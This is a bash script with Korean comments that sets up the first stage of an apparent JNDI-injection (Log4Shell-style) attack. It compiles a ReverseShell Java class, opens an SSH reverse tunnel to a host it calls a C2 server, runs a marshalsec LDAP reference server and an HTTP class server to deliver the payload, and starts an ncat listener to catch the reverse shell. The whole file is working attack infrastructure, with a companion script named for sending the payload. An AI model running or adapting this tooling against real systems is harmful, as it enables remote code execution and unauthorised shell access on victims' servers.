#!/bin/bash
# ============================================================
# 1단계 — SSH 리버스 터널 + JNDI 서버 + 리스너 기동
# ============================================================
# 순서: 이 스크립트를 먼저 실행 → 02-send-jndi-payload.sh 실행
# tmux 세션 4개를 띄운다 (tunnel, ldap, http, listener).
# 종료: tmux kill-session -t stage1
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# targets.env 로드
ENV_FILE="$SCRIPT_DIR/../common/targets.env"
if [ ! -f "$ENV_FILE" ]; then
  echo "[!] $ENV_FILE 없음. targets.env.example을 복사하여 채우세요."
  exit 1
fi
source "$ENV_FILE"

MARSHALSEC_JAR="/opt/marshalsec/target/marshalsec-0.0.3-SNAPSHOT-all.jar"
CLASS_DIR="$SCRIPT_DIR"

echo "=============================================="
echo " 1단계: SSH 리버스 터널 + JNDI 서버"
echo "=============================================="
echo " C2 EC2 EIP : $C2_EC2_EIP"
echo " C2 EC2 내부: $C2_EC2_PRIVATE"
echo " LDAP 포트  : $KALI_LDAP_PORT → C2:$KALI_LDAP_PORT"
echo " HTTP 포트  : $KALI_HTTP_PORT → C2:$KALI_HTTP_PORT"
echo " 리스너 포트: $KALI_LISTEN_PORT → C2:$KALI_LISTEN_PORT"
echo "=============================================="

# 0. Java 클래스 컴파일
echo ""
echo "[0] ReverseShell.java 컴파일..."
cd "$CLASS_DIR"
javac ReverseShell.java
echo "    ReverseShell.class 생성 완료."

# tmux 세션 생성
tmux kill-session -t stage1 2>/dev/null || true
tmux new-session -d -s stage1 -n tunnel

# 1. SSH 리버스 터널
echo "[1] SSH 리버스 터널 (tmux:tunnel)..."
tmux send-keys -t stage1:tunnel \
  "ssh -N \
   -R ${KALI_LDAP_PORT}:127.0.0.1:${KALI_LDAP_PORT} \
   -R ${KALI_HTTP_PORT}:127.0.0.1:${KALI_HTTP_PORT} \
   -R ${KALI_LISTEN_PORT}:127.0.0.1:${KALI_LISTEN_PORT} \
   -i ${C2_SSH_KEY} \
   ubuntu@${C2_EC2_EIP}" C-m

# 2. LDAP 참조 서버 (marshalsec)
echo "[2] LDAP 참조 서버 (tmux:ldap)..."
tmux new-window -t stage1 -n ldap
tmux send-keys -t stage1:ldap \
  "java -cp $MARSHALSEC_JAR marshalsec.jndi.LDAPRefServer \
   'http://127.0.0.1:${KALI_HTTP_PORT}/#ReverseShell' ${KALI_LDAP_PORT}" C-m

# 3. HTTP 클래스 서버
echo "[3] HTTP 클래스 서버 (tmux:http)..."
tmux new-window -t stage1 -n http
tmux send-keys -t stage1:http \
  "cd $CLASS_DIR && python3 -m http.server ${KALI_HTTP_PORT}" C-m

# 4. 리버스셸 리스너
echo "[4] 리버스셸 리스너 (tmux:listener)..."
tmux new-window -t stage1 -n listener
tmux send-keys -t stage1:listener \
  "ncat -lvnp ${KALI_LISTEN_PORT}" C-m

echo ""
echo "=============================================="
echo " 준비 완료! tmux attach -t stage1 으로 확인"
echo " 다음: bash 02-send-jndi-payload.sh"
echo "=============================================="
